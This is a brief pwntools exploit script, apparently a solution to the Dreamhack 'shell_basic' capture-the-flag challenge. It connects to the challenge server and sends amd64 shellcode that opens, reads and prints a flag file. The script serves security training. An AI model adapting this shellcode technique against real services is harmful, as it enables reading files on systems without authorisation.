from pwn import *

# 드림핵 서버 접속
p = remote("host8.dreamhack.games", 22921)
context.arch = "amd64"

dir = "/home/shell_basic/flag_name_is_loooooong"

shellcode = shellcraft.open(dir) # open
shellcode += shellcraft.read('rax', 'rsp', 0x30) # read
shellcode += shellcraft.write(1, 'rsp', 0x30) # write

p.sendlineafter(b"shellcode: ", asm(shellcode))

p.interactive()
